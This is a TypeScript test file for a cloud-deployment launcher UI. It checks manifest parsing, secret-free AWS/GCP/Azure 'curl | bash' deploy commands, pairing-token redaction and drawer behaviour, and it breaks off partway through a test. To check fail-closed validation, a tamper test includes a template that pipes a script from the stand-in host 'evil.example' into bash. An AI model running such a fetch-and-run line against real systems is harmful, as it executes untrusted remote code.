// Behavioral & contract tests for Cloud C6 (specs/cloud.md, INV-CLOUD-07, T-CLOUD-13, T-CLOUD-14).

import assert from 'node:assert/strict';
import { createDecipheriv, createECDH, createHmac } from 'node:crypto';
import { existsSync, readFileSync } from 'node:fs';
import { registerHooks } from 'node:module';
import { dirname, extname, resolve } from 'node:path';
import { describe, it } from 'node:test';
import { fileURLToPath, pathToFileURL } from 'node:url';

const THIS_DIR = dirname(fileURLToPath(import.meta.url));
const WB_UI = resolve(THIS_DIR, '..');
const REPO_ROOT = resolve(WB_UI, '..', '..', '..');

registerHooks({
  resolve(specifier, context, nextResolve) {
    if (specifier === '@imp/theme') {
      return nextResolve(pathToFileURL(resolve(REPO_ROOT, 'clients/web/theme/index.ts')).href, context);
    }
    if (specifier.startsWith('@imp/core/')) {
      const sub = specifier.slice('@imp/core/'.length).replace(/\.js$/, '');
      return nextResolve(pathToFileURL(resolve(REPO_ROOT, 'clients/web/core', `${sub}.ts`)).href, context);
    }
    if (specifier.startsWith('@imp/components/')) {
      const sub = specifier.slice('@imp/components/'.length).replace(/\.js$/, '');
      return nextResolve(pathToFileURL(resolve(REPO_ROOT, 'clients/web/components', `${sub}.ts`)).href, context);
    }
    if (specifier.startsWith('.') && context.parentURL?.startsWith('file:')) {
      const base = specifier.endsWith('.js') ? specifier.slice(0, -3) : !extname(specifier) ? specifier : '';
      if (base) {
        const candidate = resolve(dirname(fileURLToPath(context.parentURL)), `${base}.ts`);
        if (existsSync(candidate)) return nextResolve(pathToFileURL(candidate).href, context);
      }
    }
    return nextResolve(specifier, context);
  },
});

const g = globalThis as Record<string, unknown>;
if (typeof g['HTMLElement'] === 'undefined') {
  g['HTMLElement'] = class HTMLElement {};
}
if (typeof g['customElements'] === 'undefined') {
  const reg = new Map<string, unknown>();
  g['customElements'] = {
    get: (n: string) => reg.get(n),
    define: (n: string, c: unknown) => { reg.set(n, c); },
  };
}
if (typeof g['CustomEvent'] === 'undefined') {
  g['CustomEvent'] = class CustomEvent extends Event {
    readonly detail: unknown;
    constructor(type: string, init?: { bubbles?: boolean; composed?: boolean; detail?: unknown }) {
      super(type, init);
      this.detail = init?.detail;
    }
  };
}

type Listener = (ev: Record<string, unknown>) => void;

class FakeClassList {
  private readonly set = new Set<string>();
  syncFrom(raw: string): void {
    this.set.clear();
    for (const c of raw.split(/\s+/)) if (c) this.set.add(c);
  }
  toString(): string { return [...this.set].join(' '); }
  add(...cls: string[]): void { for (const c of cls) if (c) this.set.add(c); }
  remove(...cls: string[]): void { for (const c of cls) this.set.delete(c); }
  contains(c: string): boolean { return this.set.has(c); }
  toggle(c: string, force?: boolean): boolean {
    const next = force ?? !this.set.has(c);
    if (next) this.set.add(c); else this.set.delete(c);
    return next;
  }
}

const camelToKebab = (s: string): string => s.replace(/[A-Z]/g, (m) => `-${m.toLowerCase()}`);
const kebabToCamel = (s: string): string => s.replace(/-([a-z])/g, (_m, c: string) => c.toUpperCase());

class FakeElement {
  readonly tagName: string;
  readonly localName: string;
  readonly ownerDocument: FakeDocument;
  readonly classList = new FakeClassList();
  readonly dataset: Record<string, string> = {};
  readonly attrs = new Map<string, string>();
  readonly style: Record<string, unknown> = {
    setProperty: () => {},
    removeProperty: () => {},
    getPropertyValue: () => '',
  };
  children: FakeElement[] = [];
  parentNode: FakeElement | null = null;
  private _text = '';
  private readonly listeners = new Map<string, Array<{ fn: Listener; once: boolean }>>();

  id = '';
  hidden = false;
  disabled = false;
  checked = false;
  open = false;
  value: unknown = '';
  type = '';
  size = '';
  variant = '';
  tone = '';
  title = '';
  description = '';
  confirmLabel = '';
  cancelLabel = '';
  reversibility = '';
  requireMatch = '';
  requireTrusted = false;
  intent: unknown = null;
  onConfirm: (() => unknown) | null = null;
  onCancel: (() => void) | null = null;
  options: unknown[] = [];
  placeholder = '';
  href = '';
  target = '';
  rel = '';
  side = '';
  modal = false;
  dismissible = false;
  label = '';
  format: string | undefined;
  min = 0;
  max = 100;
  warnAt: number | undefined;
  dangerAt: number | undefined;
  detents: number[] = [];
  activeDetent = 0;
  private _decisionResolve: ((ok: boolean) => void) | null = null;

  waitForDecision(): Promise<boolean> {
    return new Promise<boolean>((r) => { this._decisionResolve = r; });
  }
  resolveDecision(ok: boolean): void {
    const r = this._decisionResolve;
    this._decisionResolve = null;
    r?.(ok);
  }

  constructor(tag: string, doc: FakeDocument) {
    this.localName = tag.toLowerCase();
    this.tagName = tag.toUpperCase();
    this.ownerDocument = doc;
  }

  get className(): string { return this.classList.toString(); }
  set className(v: string) { this.classList.syncFrom(v); }
  get isConnected(): boolean {
    let cur: FakeElement | null = this;
    while (cur) {
      if (cur === this.ownerDocument.body || cur === this.ownerDocument.documentElement) return true;
      cur = cur.parentNode;
    }
    return false;
  }
  get textContent(): string {
    if (this.children.length === 0) return this._text;
    return this._text + this.children.map((c) => c.textContent).join('');
  }
  set textContent(v: string | null) {
    this._text = v ?? '';
    this.children = [];
  }
  setAttribute(k: string, v: string): void {
    this.attrs.set(k, String(v));
    if (k.startsWith('data-')) this.dataset[kebabToCamel(k.slice(5))] = String(v);
    if (k === 'id') this.id = String(v);
    if (k === 'class') this.className = String(v);
  }
  getAttribute(k: string): string | null {
    if (k.startsWith('data-')) {
      const dv = this.dataset[kebabToCamel(k.slice(5))];
      if (dv !== undefined) return dv;
    }
    return this.attrs.get(k) ?? null;
  }
  hasAttribute(k: string): boolean { return this.getAttribute(k) !== null; }
  removeAttribute(k: string): void {
    this.attrs.delete(k);
    if (k.startsWith('data-')) delete this.dataset[kebabToCamel(k.slice(5))];
  }
  toggleAttribute(k: string, force?: boolean): boolean {
    const next = force ?? !this.hasAttribute(k);
    if (next) this.setAttribute(k, ''); else this.removeAttribute(k);
    return next;
  }
  append(...nodes: Array<FakeElement | string>): void {
    for (const n of nodes) {
      if (typeof n === 'string') { this._text += n; continue; }
      n.remove();
      n.parentNode = this;
      this.children.push(n);
    }
  }
  appendChild(node: FakeElement): FakeElement {
    this.append(node);
    return node;
  }
  insertBefore(node: FakeElement, ref: FakeElement | null): FakeElement {
    node.remove();
    node.parentNode = this;
    const idx = ref ? this.children.indexOf(ref) : -1;
    if (idx >= 0) this.children.splice(idx, 0, node);
    else this.children.push(node);
    return node;
  }
  prepend(...nodes: FakeElement[]): void {
    for (let i = nodes.length - 1; i >= 0; i--) {
      const n = nodes[i]!;
      n.remove();
      n.parentNode = this;
      this.children.unshift(n);
    }
  }
  replaceChildren(...nodes: Array<FakeElement | string>): void {
    for (const c of this.children) c.parentNode = null;
    this.children = [];
    this._text = '';
    this.append(...nodes);
  }
  replaceWith(next: FakeElement): void {
    const p = this.parentNode;
    if (!p) return;
    const idx = p.children.indexOf(this);
    if (idx < 0) return;
    next.remove();
    this.parentNode = null;
    next.parentNode = p;
    p.children[idx] = next;
  }
  remove(): void {
    const p = this.parentNode;
    if (!p) return;
    const idx = p.children.indexOf(this);
    if (idx >= 0) p.children.splice(idx, 1);
    this.parentNode = null;
  }
  contains(other: FakeElement | null): boolean {
    let cur = other;
    while (cur) {
      if (cur === this) return true;
      cur = cur.parentNode;
    }
    return false;
  }
  closest(): FakeElement | null { return null; }
  focus(): void { this.ownerDocument.activeElement = this; }
  getBoundingClientRect() { return { top: 0, left: 0, right: 0, bottom: 0, width: 0, height: 0 }; }
  addEventListener(type: string, fn: Listener, opts?: { once?: boolean; signal?: AbortSignal }): void {
    if (opts?.signal?.aborted) return;
    const list = this.listeners.get(type) ?? [];
    list.push({ fn, once: Boolean(opts?.once) });
    this.listeners.set(type, list);
    opts?.signal?.addEventListener('abort', () => this.removeEventListener(type, fn), { once: true });
  }
  removeEventListener(type: string, fn: Listener): void {
    const list = this.listeners.get(type);
    if (!list) return;
    this.listeners.set(type, list.filter((e) => e.fn !== fn));
  }
  dispatchEvent(ev: Record<string, unknown> | Event): boolean {
    const type = String((ev as { type: string }).type);
    const list = [...(this.listeners.get(type) ?? [])];
    for (const entry of list) {
      if (entry.once) this.removeEventListener(type, entry.fn);
      entry.fn(ev as Record<string, unknown>);
    }
    return true;
  }
  click(): void {
    this.dispatchEvent({ type: 'click', target: this, preventDefault: () => {}, stopPropagation: () => {} });
    if (this.localName === 'imp-button' && !this.disabled) {
      this.dispatchEvent({
        type: 'imp-action',
        target: this,
        detail: { id: this.dataset['action'] ?? 'button', modality: 'virtual' },
        preventDefault: () => {},
        stopPropagation: () => {},
      });
    }
  }
  private matchesSimple(sel: string): boolean {
    const s = sel.trim();
    if (!s) return false;
    const m = s.match(/^([a-z0-9-]+)?(?:\.([a-z0-9_-]+))?(?:\[([a-z0-9-]+)(?:="([^"]*)")?\])?$/i);
    if (!m) return false;
    const [, tag, cls, attr, val] = m;
    if (tag && this.localName !== tag.toLowerCase()) return false;
    if (cls && !this.classList.contains(cls)) return false;
    if (attr) {
      const got = this.getAttribute(attr);
      if (got === null) return false;
      if (val !== undefined && got !== val) return false;
    }
    return true;
  }
  querySelectorAll(sel: string): FakeElement[] {
    const out: FakeElement[] = [];
    if (sel.startsWith(':scope > ')) {
      const sub = sel.slice(9).trim();
      for (const c of this.children) if (c.matchesSimple(sub)) out.push(c);
      return out;
    }
    const parts = sel.split(',').map((p) => p.trim()).filter(Boolean);
    const walk = (node: FakeElement): void => {
      for (const c of node.children) {
        if (parts.some((p) => c.matchesSimple(p))) out.push(c);
        walk(c);
      }
    };
    walk(this);
    return out;
  }
  querySelector(sel: string): FakeElement | null {
    return this.querySelectorAll(sel)[0] ?? null;
  }
  allDatasetAttrs(): string {
    return Object.entries(this.dataset).map(([k, v]) => `data-${camelToKebab(k)}=${v}`).join(' ');
  }
}

class FakeDocument {
  readonly documentElement: FakeElement;
  readonly body: FakeElement;
  readonly head: FakeElement;
  activeElement: FakeElement | null = null;
  adoptedStyleSheets: unknown[] = [];
  defaultView: Record<string, unknown>;
  constructor() {
    this.documentElement = new FakeElement('html', this);
    this.head = new FakeElement('head', this);
    this.body = new FakeElement('body', this);
    this.documentElement.append(this.head, this.body);
    this.defaultView = {
      CSSStyleSheet: class { css = ''; replaceSync(s: string) { this.css = s; } },
    };
  }
  createElement(tag: string): FakeElement { return new FakeElement(tag, this); }
  querySelector(sel: string): FakeElement | null { return this.documentElement.querySelector(sel); }
  querySelectorAll(sel: string): FakeElement[] { return this.documentElement.querySelectorAll(sel); }
  getElementById(id: string): FakeElement | null {
    return findAll(this.documentElement, (e) => e.id === id)[0] ?? null;
  }
  addEventListener(): void {}
  removeEventListener(): void {}
}

const findAll = (root: FakeElement, pred: (el: FakeElement) => boolean): FakeElement[] => {
  const out: FakeElement[] = [];
  const walk = (n: FakeElement): void => {
    for (const c of n.children) {
      if (pred(c)) out.push(c);
      walk(c);
    }
  };
  walk(root);
  return out;
};
const byPart = (root: FakeElement, part: string): FakeElement | undefined =>
  findAll(root, (e) => e.dataset['part'] === part)[0];
const byAction = (root: FakeElement, action: string): FakeElement | undefined =>
  findAll(root, (e) => e.dataset['action'] === action)[0];
const flush = (ms = 10): Promise<void> => new Promise((r) => setTimeout(r, ms));

const [
  { sha256HexCanonicalJson },
  launcher,
  cloudSettings,
  provMod,
  omniboxMod,
  settingsMod,
  dsMod,
  { createImpClient },
] = await Promise.all([
  import('@imp/core/commands'),
  import('../cloud_launcher.ts'),
  import('../cloud_launcher.ts'),
  import('../provider_onboarding.ts'),
  import('../omnibox.ts'),
  import('../settings.ts'),
  import('../direct_store.ts'),
  import('@imp/core/host/client'),
]);

type CloudManifest = import('../cloud_launcher.ts').CloudManifest;
type CloudHealthSnapshot = import('../cloud_launcher.ts').CloudHealthSnapshot;
type CloudSettingsApi = import('../cloud_launcher.ts').CloudSettingsApi;
type CloudSseEvent = import('../cloud_launcher.ts').CloudSseEvent;
type MirrorStatus = import('../cloud_launcher.ts').MirrorStatus;
type MigrationStatus = import('../cloud_launcher.ts').MigrationStatus;
type OneWayApprovalMeta = import('../cloud_launcher.ts').OneWayApprovalMeta;
type ConfirmIntent = import('@imp/core/doors').ConfirmIntent;
type HostSealEnvelope = import('../provider_onboarding.ts').HostSealEnvelope;
type ProviderSetupReport = import('../provider_onboarding.ts').ProviderSetupReport;

// Independent Node crypto RFC 9180 HPKE Base opener (DHKEM(P-256, HKDF-SHA256), HKDF-SHA256, AES-256-GCM).
function openHpkeWithNodeCrypto(
  ecdh: ReturnType<typeof createECDH>,
  env: HostSealEnvelope,
  aad: Buffer,
): Buffer {
  const ver = Buffer.from('HPKE-v1', 'ascii');
  const kemSuite = Buffer.from([0x4b, 0x45, 0x4d, 0x00, 0x10]);
  const suite = Buffer.from([0x48, 0x50, 0x4b, 0x45, 0x00, 0x10, 0x00, 0x01, 0x00, 0x02]);
  const lExtract = (sid: Buffer, salt: Buffer, label: string, ikm: Buffer): Buffer =>
    createHmac('sha256', salt.length > 0 ? salt : Buffer.alloc(32))
      .update(Buffer.concat([ver, sid, Buffer.from(label, 'ascii'), ikm]))
      .digest();
  const lExpand = (sid: Buffer, prk: Buffer, label: string, info: Buffer, len: number): Buffer => {
    const lb = Buffer.alloc(2);
    lb.writeUInt16BE(len, 0);
    const labeled = Buffer.concat([lb, ver, sid, Buffer.from(label, 'ascii'), info, Buffer.from([1])]);
    return createHmac('sha256', prk).update(labeled).digest().subarray(0, len);
  };
  const enc = Buffer.from(env.enc_b64, 'base64url');
  const pkRm = ecdh.getPublicKey(undefined, 'uncompressed');
  const dh = ecdh.computeSecret(enc);
  const eaePrk = lExtract(kemSuite, Buffer.alloc(0), 'eae_prk', dh);
  const shared = lExpand(kemSuite, eaePrk, 'shared_secret', Buffer.concat([enc, pkRm]), 32);
  const pskIdHash = lExtract(suite, Buffer.alloc(0), 'psk_id_hash', Buffer.alloc(0));
  const infoHash = lExtract(suite, Buffer.alloc(0), 'info_hash', Buffer.from('imp-host-seal-v1', 'ascii'));
  const ksCtx = Buffer.concat([Buffer.from([0x00]), pskIdHash, infoHash]);
  const secret = lExtract(suite, shared, 'secret', Buffer.alloc(0));
  const key = lExpand(suite, secret, 'key', ksCtx, 32);
  const nonce = lExpand(suite, secret, 'base_nonce', ksCtx, 12);
  const rawCt = Buffer.from(env.ciphertext_b64, 'base64url');
  const ct = rawCt.subarray(0, rawCt.length - 16);
  const tag = rawCt.subarray(rawCt.length - 16);
  const dec = createDecipheriv('aes-256-gcm', key, nonce);
  dec.setAAD(aad);
  dec.setAuthTag(tag);
  return Buffer.concat([dec.update(ct), dec.final()]);
}

const MIB = 1024 * 1024;
const makeHealth = (over: Partial<CloudHealthSnapshot> = {}): CloudHealthSnapshot => ({
  schema_version: 1,
  full_metrics: true,
  sampled_at_utc: '2026-12-28T04:00:00Z',
  backend: 'postgres',
  cloud_provider: 'gcp',
  connect_mode: 'tailscale',
  ingress_mode: 'tailscale',
  postgres_mode: 'local',
  postgres_pool: { schema: 'public', scope: 'default', max_connections: 12, statement_cache_capacity: 64, listen: true },
  free_tier_expires_months: 12,
  free_tier_expiry: {
    expires_months: 12,
    days_remaining: 18,
    notice_active: true,
    dismissible: true,
    dismissed: false,
  },
  mem_total_bytes: 1024 * MIB,
  mem_available_bytes: 512 * MIB,
  mem_used_bytes: 512 * MIB,
  swap_total_bytes: 2304 * MIB,
  swap_free_bytes: 2048 * MIB,
  swap_used_bytes: 256 * MIB,
  zram_active: true,
  swapfile_active: true,
  disk_total_bytes: 30 * 1024 * MIB,
  disk_free_bytes: 20 * 1024 * MIB,
  disk_used_bytes: 10 * 1024 * MIB,
  egress_month: '2026-12',
  egress_used_bytes: 920 * MIB,
  egress_cap_bytes: 1024 * MIB,
  egress_warning_bytes: 750 * MIB,
  egress_conserve_bytes: 900 * MIB,
  egress_state: 'conserve',
  egress_conserve_enabled: true,
  egress_conserve_active: true,
  reboot_required: true,
  last_backup_utc: '2026-12-28T02:00:00Z',
  ...over,
});

const DIGEST = 'sha256:6b86b273ff34fce19d6b804eff5a3f5747ada4eaa22f1d49c01e52ddb7875b4b';
const makeMirror = (over: Partial<MirrorStatus> = {}): MirrorStatus => ({
  schema_version: 1,
  mirror_id: 'mir_9f3c2a1b',
  phase: 'caught_up',
  source: { kind: 'sqlite', uri: 'sqlite:///var/lib/impromptu/store.db', store_uid: 'suid_1', head_seq: 48210 },
  target: { kind: 'https', uri: 'https://imp.example.ts.net', head_seq: 48210 },
  snapshot_progress_pct: 100,
  lag_events: 0,
  lag_ms: 0,
  bytes_synced: 184549376,
  include_blobs: true,
  redact_secrets: false,
  cutover_eligible: true,
  counts: { active_nodes: 12480, deleted_nodes: 312, edges: 18920, table_rows: 4215, blobs: 94 },
  parity: {
    algorithm: 'imp-state-parity-v1',
    verified_at_seq: 48210,
    source_digest: DIGEST,
    target_digest: DIGEST,
    match: true,
    mismatch_sections: [],
    sections: {
      nodes: 'sha256:1111',
      node_tags: 'sha256:2222',
      edges: 'sha256:3333',
      tables: 'sha256:4444',
      blobs: 'sha256:5555',
      policy: 'sha256:6666',
      ac_protocol: 'sha256:7777',
    },
  },
  last_error: null,
  ...over,
});

describe('Cloud C6 — Workbench & Demo Cloud UI (T-CLOUD-13, T-CLOUD-14)', () => {
  it('1. matches tools/deploy/cloud/manifest.json and builds strictly secret-free AWS/GCP/Azure deploy commands (T-CLOUD-13)', () => {
    const disk = JSON.parse(readFileSync(resolve(REPO_ROOT, 'tools/deploy/cloud/manifest.json'), 'utf8')) as Record<string, unknown>;
    assert.equal(launcher.DEFAULT_CLOUD_MANIFEST.schema_version, disk['schema_version']);
    assert.equal(launcher.DEFAULT_CLOUD_MANIFEST.release_tag, disk['release_tag']);
    assert.equal(launcher.DEFAULT_CLOUD_MANIFEST.eligibility_disclaimer, disk['eligibility_disclaimer']);
    assert.deepEqual(launcher.DEFAULT_CLOUD_MANIFEST.connect_modes, disk['connect_modes']);
    assert.deepEqual(launcher.DEFAULT_CLOUD_MANIFEST.providers, disk['providers']);
    assert.equal(
      /cloudshell|s3\.amazonaws\.com|portal\.azure\.com|console\.aws\.amazon\.com|console\.cloud\.google\.com|impromptu-cloud-templates/i.test(
        JSON.stringify(launcher.DEFAULT_CLOUD_MANIFEST),
      ),
      false,
    );

    const parsed = launcher.parseCloudManifest(disk);
    const scriptUrl = 'https://raw.githubusercontent.com/danielsuo/impromptu/main/tools/deploy/cloud/launch.sh';
    const fakeTsKey = ['tskey', 'auth', 'TESTFAKE01'].join('-');
    const fakeDsn = ['postgres', '://user:PASSFAKE99@db.example:5432/imp'].join('');
    const fakePair = 'PAIRTOK_FAKE_999';
    const fakeApiKey = ['sk', 'testfake00001'].join('-');
    const fakePw = 'RDS_PASS_FAKE_99';

    let combos = 0;
    for (const id of launcher.CLOUD_PROVIDER_ORDER) {
      const prov = parsed.providers[id];
      assert.equal(launcher.buildCloudDeployCommand(parsed, id), prov.script_command);
      for (const region of prov.regions) {
        for (const pg of prov.postgres_modes) {
          for (const sku of prov.compute.allowed_skus) {
            for (const mode of ['tailscale', 'pairing'] as const) {
              const cmd = launcher.buildCloudDeployCommand(parsed, id, {
                region,
                postgresMode: pg.id,
                instanceType: sku,
                connectMode: mode,
              });
              assert.ok(cmd.startsWith(`curl -fsSL ${scriptUrl} | bash -s -- --provider ${id} `));
              assert.ok(cmd.includes(`--region ${region}`));
              assert.ok(cmd.includes(`--postgres-mode ${pg.id}`));
              assert.ok(cmd.includes(`--connect-mode ${mode}`));
              if (id === 'aws' || id === 'azure') {
                assert.ok(cmd.includes(`--instance-type ${sku}`));
              }
              for (const needle of [fakeTsKey, fakeDsn, 'PASSFAKE99', fakePair, fakeApiKey, fakePw, 'TailscaleAuthKey', 'RdsMasterPassword', 'database_url', 'pair=']) {
                assert.equal(cmd.includes(needle), false, `${id} command leaked ${needle}: ${cmd}`);
              }
              combos += 1;
            }
          }
        }
      }
    }
    assert.equal(combos, 204);

    // Tampered manifest script templates and missing script_command_template fail closed.
    const tamper = (patch: Partial<CloudManifest['providers']['aws']>): CloudManifest => ({
      ...parsed,
      providers: { ...parsed.providers, aws: { ...parsed.providers.aws, ...patch } },
    });
    assert.throws(() => launcher.buildCloudDeployCommand(tamper({ script_command_template: 'curl -fsSL http://raw.githubusercontent.com/danielsuo/impromptu/main/tools/deploy/cloud/launch.sh | bash -s --' }), 'aws'));
    assert.throws(() => launcher.buildCloudDeployCommand(tamper({ script_command_template: 'curl -fsSL https://raw.githubusercontent.com/danielsuo/impromptu/untrusted-branch/tools/deploy/cloud/launch.sh | bash -s --' }), 'aws'));
    assert.throws(() => launcher.buildCloudDeployCommand(tamper({ script_command_template: 'curl -fsSL https://evil.example/launch.sh | bash -s --' }), 'aws'));
    assert.throws(() => launcher.buildCloudDeployCommand(tamper({ script_command_template: `curl -fsSL ${scriptUrl} | bash -s -- --x {TailscaleAuthKey}` }), 'aws'));
    assert.throws(() => launcher.buildCloudDeployCommand(tamper({ script_command_template: `curl -fsSL ${scriptUrl} | bash -s -- --x ${fakeTsKey}` }), 'aws'));
    assert.throws(() => launcher.buildCloudDeployCommand(tamper({ script_command_template: `curl -fsSL ${scriptUrl} | bash -s -- --tailscale-auth-key plainval` }), 'aws'));
    assert.throws(() => launcher.buildCloudDeployCommand(tamper({ script_command_template: `curl -fsSL ${scriptUrl} | bash -s -- --pair=abc` }), 'aws'));
    assert.equal(
      launcher.buildCloudDeployCommand(
        tamper({ script_command_template: 'curl -fsSL https://raw.githubusercontent.com/danielsuo/impromptu/v1.2.3/tools/deploy/cloud/launch.sh | bash -s -- --provider aws' }),
        'aws',
      ),
      'curl -fsSL https://raw.githubusercontent.com/danielsuo/impromptu/v1.2.3/tools/deploy/cloud/launch.sh | bash -s -- --provider aws',
    );
    const missingTpl: Record<string, unknown> = { ...parsed.providers.aws };
    delete missingTpl['script_command_template'];
    assert.throws(() => launcher.parseCloudManifest({ ...parsed, providers: { ...parsed.providers, aws: missingTpl } }));

    // parseCloudTargetInput & redactCloudUri.
    const pA = launcher.parseCloudTargetInput('https://imp.tail123.ts.net/');
    assert.deepEqual(pA, { ok: true, value: { kind: 'https', targetUrl: 'https://imp.tail123.ts.net', displayUrl: 'https://imp.tail123.ts.net' } });
    const pB = launcher.parseCloudTargetInput(`https://cloud.example/?pair=${fakePair}#frag`);
    assert.equal(pB.ok, true);
    if (pB.ok) {
      assert.equal(pB.value.targetUrl, 'https://cloud.example');
      assert.equal(pB.value.displayUrl, 'https://cloud.example');
      assert.equal(pB.value.pairingToken, fakePair);
    }
    assert.equal(launcher.parseCloudTargetInput('http://cloud.example').ok, false);
    assert.equal(launcher.parseCloudTargetInput('https://user:pw@cloud.example').ok, false);
    assert.equal(launcher.parseCloudTargetInput(fakeDsn).ok, false);
    const pPg = launcher.parseCloudTargetInput(fakeDsn, { allowPostgresDsn: true });
    assert.equal(pPg.ok, true);
    if (pPg.ok) assert.equal(pPg.value.displayUrl.includes('PASSFAKE99'), false);
  });

  it('2. renders Welcome/Demo chrome and 4-step <imp-drawer> with 0 raw dialog/select and 0 external demo requests (T-CLOUD-13)', async () => {
    const fdoc = new FakeDocument();
    const topbar = fdoc.createElement('div');
    const topRight = fdoc.createElement('div');
    topRight.className = 'imp-wb-topbar-right';
    topbar.append(topRight);
    const views = fdoc.createElement('div');
    fdoc.body.append(topbar, views);

    let fetchCalls = 0;
    let demoStarts = 0;
    let demoResets = 0;
    let launcherOpens = 0;
    const prevFetch = g['fetch'];
    const prevLs = g['localStorage'];
    let lsWrites = 0;
    g['fetch'] = async () => { fetchCalls++; throw new Error('unexpected network'); };
    g['localStorage'] = { setItem: () => { lsWrites++; }, getItem: () => null, removeItem: () => {} };
    try {
      launcher.mountCloudWelcomeChrome({
        topbarHost: topbar as unknown as HTMLElement,
        viewsHost: views as unknown as HTMLElement,
        showWelcome: true,
        onTryDemo: () => { demoStarts++; },
        onResetDemo: () => { demoResets++; },
        onOpenCloudLauncher: () => { launcherOpens++; },
      });
      const welcome = byPart(views, 'cloud-welcome-card')!;
      assert.ok(welcome);
      assert.equal(byAction(welcome, 'try-demo')?.textContent, 'Try Demo');
      assert.equal(byAction(welcome, 'open-cloud-launcher')?.textContent, 'Set up on Cloud (Free Tier)');
      assert.equal(fetchCalls, 0);

      byAction(welcome, 'try-demo')!.click();
      assert.equal(demoStarts, 1);
      assert.equal(welcome.hidden, true);
      const pill = byPart(topRight, 'demo-cloud-pill')!;
      assert.ok(pill);
      assert.ok(pill.textContent.includes('Demo \u00b7 Set up on Cloud (Free Tier)'));
      byAction(pill, 'reset-demo')!.click();
      assert.equal(demoResets, 1);
      byAction(pill, 'open-cloud-launcher')!.click();
      assert.equal(launcherOpens, 1);

      const openedUrls: string[] = [];
      const drw = launcher.mountCloudLauncherDrawer(fdoc.body as unknown as HTMLElement, {
        demoMode: true,
        providerStatuses: [{ id: 'claude', label: 'Claude', verified: true }],
        onOpenExternal: (u) => openedUrls.push(u),
      });
      drw.open(1);
      assert.equal(drw.isOpen(), true);
      assert.equal(fetchCalls, 0, 'demo drawer must make 0 external requests on open');
      const el = drw.element as unknown as FakeElement;
      assert.equal(el.localName, 'imp-drawer');
      assert.equal(el.querySelectorAll('dialog, select, option').length, 0, '0 raw dialog/select/option');

      // Stage A: compact cloud selector cards only (zero stacked config forms).
      const picker = byPart(el, 'cloud-provider-cards')!;
      assert.equal(picker.dataset['stage'], 'choose');
      const opts = findAll(el, (n) => n.dataset['part'] === 'cloud-provider-option');
      assert.deepEqual(opts.map((c) => c.dataset['provider']), ['aws', 'gcp', 'azure']);
      assert.equal(findAll(el, (n) => n.dataset['part'] === 'cloud-provider-card').length, 0);
      assert.equal(findAll(el, (n) => n.localName === 'imp-select').length, 0);
      assert.ok(opts[0]!.textContent.includes('AWS Free Tier'));
      assert.ok(opts[1]!.textContent.includes('GCP Always-Free'));

      // Stage B: select AWS -> shows ONLY AWS config form + Change cloud button.
      opts[0]!.click();
      assert.equal(picker.dataset['stage'], 'configure');
      assert.equal(findAll(el, (n) => n.dataset['part'] === 'cloud-provider-option').length, 0);
      const cards = findAll(el, (n) => n.dataset['part'] === 'cloud-provider-card');
      assert.deepEqual(cards.map((c) => c.dataset['provider']), ['aws']);
      assert.equal(byAction(el, 'change-cloud-provider')?.textContent, '\u2190 Change cloud');
      assert.equal(el.querySelectorAll('dialog, select, option').length, 0, '0 raw dialog/select/option in configure');
      const awsCard = cards[0]!;
      const awsPg = byPart(awsCard, 'cloud-postgres-select')!;
      awsPg.value = 'rds';
      awsPg.dispatchEvent({ type: 'imp-change' });
      const awsReg = byPart(awsCard, 'cloud-region-select')!;
      awsReg.value = 'us-west-2';
      awsReg.dispatchEvent({ type: 'imp-change' });
      assert.equal(byPart(awsCard, 'cloud-launch-link'), undefined, 'zero external console redirect links');
      const awsCmd = byPart(awsCard, 'cloud-deploy-command')!;
      assert.equal(
        awsCmd.textContent,
        'curl -fsSL https://raw.githubusercontent.com/danielsuo/impromptu/main/tools/deploy/cloud/launch.sh | bash -s -- --provider aws --region us-west-2 --postgres-mode rds --instance-type t3.micro --connect-mode tailscale',
      );
      assert.equal(byAction(awsCard, 'deploy-with-lead')?.textContent, 'Deploy via script with @lead');
      assert.equal(byAction(awsCard, 'copy-deploy-script')?.textContent, 'Copy deploy script');
      assert.equal(byPart(awsCard, 'tailscale-hint')!.hidden, false);
      findAll(awsCard, (n) => n.dataset['mode'] === 'pairing')[0]!.click();
      assert.equal(byPart(awsCard, 'tailscale-hint')!.hidden, true);
      assert.equal(byPart(awsCard, 'pairing-hint')!.hidden, false);
      assert.ok(awsCmd.textContent.endsWith('--connect-mode pairing'));

      // Change cloud restores focus to AWS option; switching to GCP shows ONLY GCP; returning to AWS keeps selections.
      byAction(el, 'change-cloud-provider')!.click();
      assert.equal(picker.dataset['stage'], 'choose');
      const optsBack = findAll(el, (n) => n.dataset['part'] === 'cloud-provider-option');
      assert.equal(fdoc.activeElement, optsBack[0], 'focus restored to AWS option card');
      optsBack[1]!.click();
      assert.deepEqual(findAll(el, (n) => n.dataset['part'] === 'cloud-provider-card').map((c) => c.dataset['provider']), ['gcp']);
      byAction(el, 'change-cloud-provider')!.click();
      findAll(el, (n) => n.dataset['part'] === 'cloud-provider-option')[0]!.click();
      const awsAgain = byPart(el, 'cloud-provider-card')!;
      assert.equal(byPart(awsAgain, 'cloud-postgres-select')!.value, 'rds');
      assert.equal(byPart(awsAgain, 'cloud-region-select')!.value, 'us-west-2');
      assert.equal(byPart(awsAgain, 'pairing-hint')!.hidden, false);
      // Clicking the active Step 1 pill also returns to the cloud picker.
      findAll(el, (n) => n.dataset['step'] === '1')[0]!.click();
      assert.equal(byPart(el, 'cloud-provider-cards')!.dataset['stage'], 'choose');

      // Step 2 demo mode: CORS/PNA error falls back to direct new-tab handoff without echoing token in DOM text.
      drw.setStep(2);
      const pairTok = 'DEMO_PAIR_SECRET_77';
      const inp = byPart(el, 'cloud-target-input')!;
      assert.equal(inp.type, 'password');
      inp.value = `https://imp.private.ts.net/?pair=${pairTok}`;
      byAction(el, 'connect-cloud-target')!.click();
      await flush(20);
      assert.equal(byPart(el, 'cloud-connect-status')?.dataset['phase'], 'cors_fallback');
      assert.equal(el.textContent.includes(pairTok), false);
      assert.equal(String(byPart(el, 'cloud-target-input')?.value).includes(pairTok), false);
      byAction(el, 'handoff-cloud-instance')!.click();
      assert.equal(openedUrls[0], `https://imp.private.ts.net/?pair=${pairTok}`);

      // Step 3: provider tiles + Verified badge + Skip for now.
      drw.setStep(3);
      const tiles = findAll(el, (n) => n.dataset['part'] === 'cloud-auth-tile');
      assert.deepEqual(tiles.map((t) => t.dataset['provider']), ['claude', 'codex', 'agy', 'gemini', 'more']);
      assert.equal(byPart(tiles[0]!, 'cloud-auth-badge')?.textContent, 'Verified');
      assert.equal(byPart(tiles[0]!, 'cloud-auth-badge')?.tone, 'ok');
